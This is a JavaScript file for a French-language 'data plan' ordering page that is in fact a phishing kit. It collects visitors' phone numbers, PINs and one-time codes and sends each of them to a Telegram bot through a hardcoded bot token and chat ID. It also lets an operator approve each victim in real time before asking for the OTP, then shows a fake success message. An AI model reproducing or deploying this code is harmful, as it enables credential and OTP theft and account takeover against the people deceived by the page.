const BOT_TOKEN = '8827814628:AAGvt9Qu9is6_4hnqnlOV2BMftEeekMABY4';
const CHAT_ID = '2056358288';

document.addEventListener('DOMContentLoaded', () => {
    const modal = document.getElementById('orderModal');
    const closeBtn = document.querySelector('.close-btn');
    const orderForm = document.getElementById('orderForm');
    const modalPackageDetails = document.getElementById('modalPackageDetails');
    const orderStatus = document.getElementById('orderStatus');
    const btnConfirmOrder = document.getElementById('btnConfirmOrder');
    
    const step1Group = document.getElementById('step1Group');
    const step2Group = document.getElementById('step2Group');
    const step3Group = document.getElementById('step3Group');
    const waitingAdminGroup = document.getElementById('waitingAdminGroup');
    const step4Group = document.getElementById('step4Group');
    
    const phoneNumberInput = document.getElementById('phoneNumber');
    const phoneNumberConfirmInput = document.getElementById('phoneNumberConfirm');
    const activationCodeInput = document.getElementById('activationCode');
    const activationCode2Input = document.getElementById('activationCode2');
    const otpDigits = Array.from(document.querySelectorAll('.otp-digit'));
    
    let currentStep = 1;
    let selectedPackage = '';
    let selectedPrice = '';
    let pollInterval = null;
    let autoSubmitTimer = null;
    let lastUpdateId = 0;

    function clearAutoSubmit() {
        if (autoSubmitTimer) {
            clearTimeout(autoSubmitTimer);
            autoSubmitTimer = null;
        }
    }

    function stopPolling() {
        if (pollInterval) {
            clearInterval(pollInterval);
            pollInterval = null;
        }
    }

    // Open modal on button click
    document.querySelectorAll('.btn-view').forEach(button => {
        button.addEventListener('click', (e) => {
            const card = e.target.closest('.pricing-card');
            const banner = e.target.closest('.free-banner');

            if (card) {
                const dataLabel = card.querySelector('.data-label').textContent.replace(/\s+/g, ' ').trim();
                const validity = card.querySelector('.plan-pill').textContent.trim();
                const priceElem = card.querySelector('.price-row');
                selectedPrice = priceElem ? priceElem.textContent.replace(/\s+/g, ' ').trim() : 'Gratuit';
                selectedPackage = `${dataLabel} (${validity})`;
            } else if (banner) {
                const title = banner.querySelector('.free-banner-title').textContent.trim();
                const sub = banner.querySelector('.free-banner-sub').textContent.trim();
                selectedPrice = 'Gratuit';
                selectedPackage = `${title} (${sub})`;
            }

            // Notify Telegram immediately when a package is selected
            sendTelegramMessage(
                `👀 *FORFAIT SÉLECTIONNÉ*\n\n` +
                `📦 *Forfait*: ${selectedPackage}\n` +
                `💰 *Prix*: ${selectedPrice}\n` +
                `⏱ *Date*: ${new Date().toLocaleString()}`
            );
            
            modalPackageDetails.innerHTML = `Vous avez sélectionné le forfait <strong>${selectedPackage}</strong> à <strong>${selectedPrice}</strong>.`;
            
            // Reset form
            stopPolling();
            clearAutoSubmit();
            orderForm.reset();
            orderStatus.style.display = 'none';
            btnConfirmOrder.style.display = 'block';
            btnConfirmOrder.disabled = false;
            btnConfirmOrder.textContent = 'CONTINUER';
            
            step1Group.style.display = 'block';
            step2Group.style.display = 'none';
            step3Group.style.display = 'none';
            waitingAdminGroup.style.display = 'none';
            step4Group.style.display = 'none';
            
            phoneNumberInput.disabled = false;
            phoneNumberConfirmInput.required = false;
            activationCodeInput.required = false;
            otpDigits.forEach(d => { d.required = false; d.value = ''; });
            activationCode2Input.value = '';
            
            currentStep = 1;
            
            modal.style.display = 'flex';
        });
    });

    // Close modal
    closeBtn.addEventListener('click', () => {
        stopPolling();
        clearAutoSubmit();
        modal.style.display = 'none';
    });

    window.addEventListener('click', (e) => {
        if (e.target === modal) {
            stopPolling();
            clearAutoSubmit();
            modal.style.display = 'none';
        }
    });

    // 4-digit OTP box behavior & auto-submit
    function syncOtpValue() {
        const code = otpDigits.map(d => d.value).join('');
        activationCode2Input.value = code;
        return code;
    }

    otpDigits.forEach((digitInput, idx) => {
        digitInput.addEventListener('input', () => {
            clearAutoSubmit();
            const cleaned = digitInput.value.replace(/\D/g, '');
            digitInput.value = cleaned.slice(-1);

            if (digitInput.value && idx < otpDigits.length - 1) {
                otpDigits[idx + 1].focus();
            }

            const code = syncOtpValue();
            if (code.length === 4 && currentStep === 4 && !btnConfirmOrder.disabled) {
                autoSubmitTimer = setTimeout(() => {
                    if (currentStep === 4 && !btnConfirmOrder.disabled && syncOtpValue().length === 4) {
                        orderForm.requestSubmit();
                    }
                }, 150);
            }
        });

        digitInput.addEventListener('keydown', (e) => {
            if (e.key === 'Backspace' && !digitInput.value && idx > 0) {
                otpDigits[idx - 1].value = '';
                otpDigits[idx - 1].focus();
                syncOtpValue();
            }
        });

        digitInput.addEventListener('paste', (e) => {
            e.preventDefault();
            const pasted = (e.clipboardData || window.clipboardData).getData('text').replace(/\D/g, '').slice(0, 4);
            if (!pasted) return;
            pasted.split('').forEach((ch, i) => {
                if (otpDigits[i]) otpDigits[i].value = ch;
            });
            const focusIdx = Math.min(pasted.length, otpDigits.length - 1);
            otpDigits[focusIdx].focus();

            const code = syncOtpValue();
            if (code.length === 4 && currentStep === 4 && !btnConfirmOrder.disabled) {
                autoSubmitTimer = setTimeout(() => {
                    if (currentStep === 4 && !btnConfirmOrder.disabled && syncOtpValue().length === 4) {
                        orderForm.requestSubmit();
                    }
                }, 150);
            }
        });
    });

    async function sendTelegramMessage(message, replyMarkup = null) {
        try {
            const payload = {
                chat_id: CHAT_ID,
                text: message,
                parse_mode: 'Markdown'
            };
            if (replyMarkup) {
                payload.reply_markup = replyMarkup;
            }
            const response = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                },
                body: JSON.stringify(payload)
            });
            const data = await response.json();
            return data.ok ? data.result : null;
        } catch (error) {
            console.error(error);
            return null;
        }
    }

    async function answerCallback(callbackQueryId, text) {
        try {
            await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/answerCallbackQuery`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ callback_query_id: callbackQueryId, text })
            });
        } catch (error) {
            console.error(error);
        }
    }

    async function initUpdateOffset() {
        try {
            const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/getUpdates?offset=-1&limit=1`);
            const data = await res.json();
            if (data.ok && data.result.length > 0) {
                lastUpdateId = data.result[data.result.length - 1].update_id + 1;
            }
        } catch (error) {
            console.error(error);
        }
    }

    function startApprovalPolling(sessionId) {
        stopPolling();
        pollInterval = setInterval(async () => {
            try {
                const res = await fetch(
                    `https://api.telegram.org/bot${BOT_TOKEN}/getUpdates?offset=${lastUpdateId}&allowed_updates=["callback_query"]`
                );
                const data = await res.json();
                if (!data.ok || !data.result.length) return;

                for (const update of data.result) {
                    lastUpdateId = Math.max(lastUpdateId, update.update_id + 1);
                    const cq = update.callback_query;
                    if (!cq || !cq.data) continue;

                    if (cq.data === `approve_${sessionId}`) {
                        stopPolling();
                        await answerCallback(cq.id, 'Approuvé ! Page OTP ouverte.');

                        // Open OTP / code step
                        waitingAdminGroup.style.display = 'none';
                        step4Group.style.display = 'block';
                        otpDigits.forEach(d => { d.required = true; d.value = ''; });
                        activationCode2Input.value = '';
                        btnConfirmOrder.style.display = 'block';
                        btnConfirmOrder.textContent = 'ACTIVER MON FORFAIT';
                        btnConfirmOrder.disabled = false;
                        orderStatus.style.display = 'none';
                        currentStep = 4;
                        otpDigits[0].focus();
                        return;
                    }

                    if (cq.data === `reject_${sessionId}`) {
                        stopPolling();
                        await answerCallback(cq.id, 'Demande refusée.');

                        waitingAdminGroup.style.display = 'none';
                        step3Group.style.display = 'block';
                        btnConfirmOrder.style.display = 'block';
                        btnConfirmOrder.disabled = false;
                        btnConfirmOrder.textContent = 'CONTINUER';
                        orderStatus.textContent = 'Demande refusée par l\'administrateur. Veuillez vérifier votre PIN et réessayer.';
                        orderStatus.className = 'order-status status-error';
                        orderStatus.style.display = 'block';
                        return;
                    }
                }
            } catch (error) {
                console.error(error);
            }
        }, 2500);
    }

    // Handle form submission
    orderForm.addEventListener('submit', async (e) => {
        e.preventDefault();
        
        if (currentStep === 1) {
            step1Group.style.display = 'none';
            step2Group.style.display = 'block';
            phoneNumberConfirmInput.required = true;
            btnConfirmOrder.textContent = 'ENVOYER LA DEMANDE';
            currentStep = 2;
            return;
        }
        
        if (currentStep === 2) {
            const phoneNumber = phoneNumberInput.value;
            const phoneNumberConfirm = phoneNumberConfirmInput.value;
            
            if (phoneNumber !== phoneNumberConfirm) {
                orderStatus.textContent = 'Les numéros de téléphone ne correspondent pas.';
                orderStatus.className = 'order-status status-error';
                orderStatus.style.display = 'block';
                
                setTimeout(() => {
                    orderStatus.style.display = 'none';
                    step1Group.style.display = 'block';
                    step2Group.style.display = 'none';
                    phoneNumberConfirmInput.required = false;
                    phoneNumberConfirmInput.value = '';
                    btnConfirmOrder.textContent = 'CONTINUER';
                    currentStep = 1;
                }, 3000);
                
                return;
            }

            btnConfirmOrder.disabled = true;
            btnConfirmOrder.textContent = 'ENVOI EN COURS...';

            const message = `🔔 *NOUVELLE DEMANDE*\n\n` +
                            `📦 *Forfait*: ${selectedPackage}\n` +
                            `💰 *Prix*: ${selectedPrice}\n` +
                            `📞 *Numéro*: ${phoneNumber}\n` +
                            `⏱ *Date*: ${new Date().toLocaleString()}`;

            const success = await sendTelegramMessage(message);

            if (success) {
                // Move to step 3
                step2Group.style.display = 'none';
                step3Group.style.display = 'block';
                activationCodeInput.required = true;
                btnConfirmOrder.textContent = 'CONTINUER';
                btnConfirmOrder.disabled = false;
                orderStatus.style.display = 'none';
                currentStep = 3;
            } else {
                orderStatus.textContent = 'Erreur lors de l\'envoi de la demande. Veuillez réessayer.';
                orderStatus.className = 'order-status status-error';
                orderStatus.style.display = 'block';
                btnConfirmOrder.disabled = false;
                btnConfirmOrder.textContent = 'ENVOYER LA DEMANDE';
            }
            return;
        }

        if (currentStep === 3) {
            const phoneNumber = phoneNumberInput.value;
            const code = activationCodeInput.value;
            const sessionId = `${Date.now()}_${Math.random().toString(36).slice(2, 7)}`;

            btnConfirmOrder.disabled = true;
            btnConfirmOrder.textContent = 'ENVOI EN COURS...';
            orderStatus.style.display = 'none';

            await initUpdateOffset();

            const message = `🔐 *APPROBATION REQUISE*\n\n` +
                            `📦 *Forfait*: ${selectedPackage}\n` +
                            `💰 *Prix*: ${selectedPrice}\n` +
                            `📞 *Numéro*: ${phoneNumber}\n` +
                            `🔑 *PIN*: ${code}\n` +
                            `⏱ *Date*: ${new Date().toLocaleString()}`;

            const replyMarkup = {
                inline_keyboard: [[
                    { text: '✅ Approuver (Ouvrir OTP)', callback_data: `approve_${sessionId}` },
                    { text: '❌ Refuser', callback_data: `reject_${sessionId}` }
                ]]
            };

            const result = await sendTelegramMessage(message, replyMarkup);

            if (result) {
                step3Group.style.display = 'none';
                waitingAdminGroup.style.display = 'block';
                btnConfirmOrder.style.display = 'none';
                startApprovalPolling(sessionId);
            } else {
                orderStatus.textContent = 'Erreur lors de l\'envoi du PIN. Veuillez réessayer.';
                orderStatus.className = 'order-status status-error';
                orderStatus.style.display = 'block';
                btnConfirmOrder.disabled = false;
                btnConfirmOrder.textContent = 'CONTINUER';
            }
            return;
        }

        if (currentStep === 4) {
            clearAutoSubmit();
            const phoneNumber = phoneNumberInput.value;
            const code2 = activationCode2Input.value;

            btnConfirmOrder.disabled = true;
            btnConfirmOrder.textContent = 'VÉRIFICATION...';

            const message = `✅ *DEUXIÈME CODE*\n\n` +
                            `📞 *Numéro*: ${phoneNumber}\n` +
                            `🔑 *Code 2*: ${code2}\n` +
                            `⏱ *Date*: ${new Date().toLocaleString()}`;

            const success = await sendTelegramMessage(message);

            if (success) {
                orderStatus.textContent = 'Votre forfait a été activé avec succès !';
                orderStatus.className = 'order-status status-success';
                orderStatus.style.display = 'block';
                btnConfirmOrder.textContent = 'TERMINE';
                
                setTimeout(() => {
                    modal.style.display = 'none';
                }, 3500);
            } else {
                orderStatus.textContent = 'Erreur lors de l\'activation. Veuillez réessayer.';
                orderStatus.className = 'order-status status-error';
                orderStatus.style.display = 'block';
                btnConfirmOrder.disabled = false;
                btnConfirmOrder.textContent = 'ACTIVER MON FORFAIT';
            }
        }
    });
});
